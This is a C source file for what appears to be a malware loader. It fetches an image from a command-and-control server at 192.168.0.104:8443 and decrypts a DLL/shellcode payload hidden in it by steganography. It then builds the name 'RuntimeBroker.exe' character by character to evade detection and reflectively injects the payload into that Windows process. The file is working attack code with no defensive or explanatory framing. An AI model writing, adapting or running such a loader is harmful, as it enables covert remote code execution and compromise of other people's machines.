#include <stdio.h>
#include "execute/Steganography.h"
#include "execute/injector.h"
#include "Utils/obfuscate.h"

int main(){
    printf("[*] Starting loader execution...\n");

    printf("[*] Fetching image from C2 (192.168.0.104:8443)...\n");
    ImageInfo image = GetImage(L"192.168.0.104", 8443);
    if(image.ImageBlob.empty()){
        printf("[-] ERROR: Failed to fetch image or ImageBlob is empty!\n");
        return 1;
    }
    printf("[+] Image fetched successfully! Size: %zu bytes\n", image.ImageBlob.size());

    printf("[*] Extracting and decrypting payload (DLL) from image...\n");
    ImageInfo result = ExtractShellCode(image.ImageBlob);
    if(result.shellcode.empty()){
        printf("[-] ERROR: Failed to extract/decrypt payload (shellcode/DLL blob is empty)!\n");
        return 1;
    }
    printf("[+] Payload extracted successfully! DLL/Shellcode size: %zu bytes\n", result.shellcode.size());

    // Собираем "RuntimeBroker.exe" посимвольно на стеке в виде широкой строки (wchar_t)
    wchar_t targetName[18];
    targetName[0]  = L'R';
    targetName[1]  = L'u';
    targetName[2]  = L'n';
    targetName[3]  = L't';
    targetName[4]  = L'i';
    targetName[5]  = L'm';
    targetName[6]  = L'e';
    targetName[7]  = L'B';
    targetName[8]  = L'r';
    targetName[9]  = L'o';
    targetName[10] = L'k';
    targetName[11] = L'e';
    targetName[12] = L'r';
    targetName[13] = L'.';
    targetName[14] = L'e';
    targetName[15] = L'x';
    targetName[16] = L'e';
    targetName[17] = L'\0'; // Терминатор строки

    printf("[*] Searching for target process PID...\n");
    
    DWORD targetPid = GetPidByName(targetName);
    if (targetPid == 0) {
        printf("[-] ERROR: Target process RuntimeBroker.exe not found!\n");
        return 1;
    }
    printf("[+] Target process found! PID: %u\n", targetPid);

    DWORD exitCode = 0;
    printf("[*] Attempting reflective DLL injection into PID %u...\n", targetPid);
    
    HMODULE hMod = LoadLibraryR(result.shellcode, targetPid, &exitCode);
    if(!hMod){
        printf("[-] ERROR: Reflective DLL injection failed! LoadLibraryR returned NULL.\n");
        return 1;
    }
    
    printf("[+] SUCCESS! DLL injected reflectively. HModule handle: %p, ExitCode: %u\n", (void*)hMod, exitCode);
    return 0;
}